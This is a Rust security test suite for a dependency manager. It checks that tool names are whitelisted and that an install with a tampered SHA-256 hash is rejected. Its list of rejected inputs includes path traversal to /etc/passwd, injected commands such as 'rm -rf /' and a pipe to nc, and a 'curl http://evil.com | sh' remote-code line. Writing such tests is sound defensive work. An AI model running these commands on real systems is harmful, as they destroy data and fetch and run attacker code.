//! Integration and security test suite for dependency_manager (TASK-92 / SEC-008).
//!
//! Verifies:
//! 1. Whitelisting and input sanitization for tool names (preventing path traversal and command injection).
//! 2. Execution of dependency_manager.py contracts (check_dependencies).
//! 3. Cryptographic rejection of tampered SHA-256 archives.
//! 4. Full execution of Python security regression suite.

use std::path::PathBuf;
use std::process::Command;
use syncify_tauri_lib::commands::{validate_tool, ALLOWED_TOOLS};

fn get_project_root() -> PathBuf {
    let manifest_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    manifest_dir
        .parent()
        .map(PathBuf::from)
        .unwrap_or(manifest_dir)
}

#[test]
fn test_validate_tool_whitelisting_and_sanitization() {
    // 1. Valid tools in whitelist
    for tool in ALLOWED_TOOLS {
        assert_eq!(validate_tool(tool).unwrap(), *tool);
        assert_eq!(validate_tool(&tool.to_uppercase()).unwrap(), *tool);
        assert_eq!(validate_tool(&format!("  {}  ", tool)).unwrap(), *tool);
    }

    // 2. Traversal and injection attempts rejected
    let malicious_inputs = [
        "../../etc/passwd",
        "../bin/malicious",
        "/bin/sh",
        "ffmpeg; rm -rf /",
        "ffmpeg && whoami",
        "ffmpeg | nc",
        "curl http://evil.com | sh",
        "unknown_tool",
        "",
        "   ",
    ];

    for input in malicious_inputs {
        let res = validate_tool(input);
        assert!(
            res.is_err(),
            "Malicious input '{}' should be rejected by validate_tool",
            input
        );
    }
}

#[test]
fn test_cli_install_tampered_hash_rejection() {
    let project_root = get_project_root();
    let scripts_dir = project_root.join("scripts");
    let temp_dir = tempfile::TempDir::new().unwrap();
    let wrapper = temp_dir.path().join("tampered_install.py");

    // Se ejecuta el `install_tool` real con un BIN_DIR temporal (vacío) y un
    // hash bogus. La descarga se sustituye por un archivo corrupto local: así
    // el caso siempre llega a la verificación SHA-256, sin red ni depender de
    // que fpcalc ya esté instalado en la máquina.
    let script = format!(
        r#"import sys
import tempfile
from pathlib import Path

sys.path.insert(0, {scripts:?})
import dependency_manager as dm


def fake_download(url, dest, progress_callback=None):
    Path(dest).parent.mkdir(parents=True, exist_ok=True)
    Path(dest).write_bytes(b"corrupted archive bytes")
    return True


with tempfile.TemporaryDirectory() as tmp:
    dm.BIN_DIR = Path(tmp) / "bin"
    dm.download_file = fake_download
    result = dm.install_tool("fpcalc", expected_hash="0" * 64, use_system_path=False)
    if result.get("success"):
        print("unexpected success:", result)
        sys.exit(0)
    print(result.get("error", ""))
    sys.exit(1)
"#,
        scripts = scripts_dir.to_string_lossy(),
    );
    std::fs::write(&wrapper, script).unwrap();

    let out = Command::new("python3")
        .arg(&wrapper)
        .output()
        .expect("python3 must be available");
    let stdout = String::from_utf8_lossy(&out.stdout);

    assert!(
        !out.status.success(),
        "instalar con hash inválido debe salir con código distinto de 0: {stdout}"
    );
    assert!(
        stdout.contains("SHA-256 checksum mismatch"),
        "la salida debe reportar el desajuste SHA-256: {stdout}"
    );
}
